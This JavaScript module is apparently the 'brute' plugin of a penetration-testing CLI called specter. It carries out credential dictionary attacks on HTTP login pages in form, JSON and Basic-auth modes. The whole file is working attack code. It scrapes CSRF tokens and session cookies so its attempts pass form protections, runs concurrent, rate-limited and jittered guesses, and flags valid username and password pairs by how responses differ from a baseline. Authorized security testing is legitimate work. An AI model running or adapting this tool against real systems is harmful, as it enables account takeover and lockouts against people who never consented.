import { request } from '../core/http.js';
import { pool, sleep } from '../core/pool.js';
import { loadWordlist } from '../core/wordlists.js';

function normalize(t) { return /^https?:\/\//i.test(t) ? t : 'https://' + t; }
function listFrom(value, fallbackBuiltin) {
  if (!value) return fallbackBuiltin ? loadWordlist(null, fallbackBuiltin) : [];
  try { return loadWordlist(value); } catch { return [value]; }
}

const CSRF_FIELDS = ['csrf_token', 'csrf', '_csrf', '_token', 'authenticity_token', 'csrfmiddlewaretoken', '__RequestVerificationToken', 'csrfToken'];

// Pull hidden CSRF token + session cookies from the login page.
async function prime(url, opts) {
  try {
    const res = await request(url, { timeout: opts.timeout || 10000 });
    const cookies = (res.headers['set-cookie'] || []).map((c) => c.split(';')[0]).join('; ');
    let token = null, field = null;
    const val = `["']?([^"'\\s>]+)["']?`;
    for (const f of CSRF_FIELDS) {
      const name = `name=["']?${f}["']?`;
      const m = res.body.match(new RegExp(`${name}[^>]*?value=${val}`, 'i'))
        || res.body.match(new RegExp(`value=${val}[^>]*?${name}`, 'i'))
        // JSON/meta style: "csrf_token":"...", or <meta name=csrf content=...>
        || res.body.match(new RegExp(`["']?${f}["']?\\s*[:=]\\s*["']([^"']+)["']`, 'i'))
        || res.body.match(new RegExp(`<meta[^>]*name=["']?${f}["']?[^>]*content=${val}`, 'i'));
      if (m) { token = m[1]; field = f; break; }
    }
    return { cookies, token, field };
  } catch { return { cookies: '', token: null, field: null }; }
}

export default {
  name: 'brute',
  summary: 'Credential / dictionary attack on an HTTP login (form, JSON or Basic) — authorized only',
  usage: 'specter brute <url> --users <file|name> [--passwords <file>] [--basic] [--json-body] [--csrf auto] [--data "u=^USER^&p=^PASS^"] [--fail "Invalid"] [--rate 6]',
  intrusive: true,
  needsTarget: true,

  async run({ target, opts, log, c }) {
    const url = normalize(target);
    const users = listFrom(opts.users || opts.user, null);
    const passwords = listFrom(opts.passwords || opts.password, 'passwords.txt');
    if (!users.length) { log.err('Provide credentials: --users <file|name>'); return { sections: [] }; }

    const mode = opts.basic ? 'basic' : opts['json-body'] ? 'json' : 'form';
    const total = users.length * passwords.length;
    log.step(`Dictionary attack — ${c.bold(url)} ${c.dim(`[${mode}] ${users.length}×${passwords.length} = ${total}`)}`);
    log.warn('This is noisy, can lock accounts and is logged. Only run it where you are authorized.');

    const concurrency = Math.max(1, Math.min(opts.concurrency || 4, 16));
    const rate = opts.rate || (mode === 'basic' ? 8 : 6);

    // CSRF / session priming (form mode)
    let primed = { cookies: '', token: null, field: null };
    if (mode !== 'basic' && (opts.csrf || mode === 'form')) {
      primed = await prime(url, opts);
      if (primed.token) log.info(`CSRF token found (${c.cyan(primed.field)}) — will be included.`);
      if (primed.cookies) log.info('Session cookie captured from login page.');
    }

    const fail = opts.fail ? new RegExp(opts.fail, 'i') : null;
    const success = opts.success ? new RegExp(opts.success, 'i') : null;
    let baseline = null;
    try {
      baseline = await attempt(url, mode, opts, '__specter_nobody__', '__specter_' + Math.random().toString(36).slice(2), primed);
      log.info(`Baseline (bad creds): HTTP ${baseline.status}, ${baseline.len} bytes`);
    } catch (e) { log.warn(`no baseline: ${e.message}`); }

    const isSuccess = (res) => {
      if (success) return success.test(res.body);
      if (fail) return !fail.test(res.body);
      if (!baseline) return res.status >= 200 && res.status < 400;
      if (res.status !== baseline.status) return true;
      if (res.status >= 300 && res.status < 400) return true;
      return Math.abs(res.len - baseline.len) > 48;
    };

    const pairs = [];
    for (const u of users) for (const p of passwords) pairs.push([u, p]);
    const hits = [];
    let stop = false;
    await pool(pairs, async ([u, p]) => {
      if (stop && !opts.continue) return;
      let res;
      try { res = await attempt(url, mode, opts, u, p, primed); } catch { return; }
      if (isSuccess(res)) {
        hits.push({ username: u, password: p, status: res.status });
        log.find(`${c.green('VALID')}  ${u} : ${c.bold(p)} ${c.dim(`(HTTP ${res.status})`)}`);
        if (!opts.continue) stop = true;
      }
    }, { concurrency, rate, onProgress: (d, t) => log.status(`${d}/${t} attempts…`) });

    log.clearStatus();
    if (!hits.length) log.warn('No valid credentials found.');
    else log.ok(`${hits.length} valid credential(s) found`);

    return { sections: [{ title: `Dictionary attack — ${url}`, severity: hits.length ? 'high' : 'low', summary: `${hits.length} valid of ${total} attempts [${mode}]`, rows: hits, columns: ['username', 'password', 'status'] }] };
  },
};

async function attempt(url, mode, opts, user, pass, primed = {}) {
  if (opts.jitter) await sleep(Math.random() * opts.jitter);
  const headers = {};
  if (primed.cookies) headers.cookie = primed.cookies;

  if (mode === 'basic') {
    headers.authorization = 'Basic ' + Buffer.from(`${user}:${pass}`).toString('base64');
    const res = await request(url, { headers, maxRedirects: 0, timeout: opts.timeout || 10000, maxBytes: 60_000 });
    return { status: res.status, len: res.body.length, body: res.body };
  }

  if (mode === 'json') {
    const tmpl = opts.data || '{"username":"^USER^","password":"^PASS^"}';
    const body = tmpl.replace(/\^USER\^/g, jsonEsc(user)).replace(/\^PASS\^/g, jsonEsc(pass));
    headers['content-type'] = 'application/json';
    const res = await request(url, { method: 'POST', headers, body, maxRedirects: 0, timeout: opts.timeout || 10000, maxBytes: 60_000 });
    return { status: res.status, len: res.body.length, body: res.body };
  }

  // form
  let tmpl = opts.data || 'username=^USER^&password=^PASS^';
  if (primed.token && primed.field && !tmpl.includes(primed.field)) tmpl += `&${primed.field}=${encodeURIComponent(primed.token)}`;
  const body = tmpl.replace(/\^USER\^/g, encodeURIComponent(user)).replace(/\^PASS\^/g, encodeURIComponent(pass));
  headers['content-type'] = 'application/x-www-form-urlencoded';
  const res = await request(url, { method: 'POST', headers, body, maxRedirects: 0, timeout: opts.timeout || 10000, maxBytes: 60_000 });
  return { status: res.status, len: res.body.length, body: res.body };
}

const jsonEsc = (s) => s.replace(/\\/g, '\\\\').replace(/"/g, '\\"');
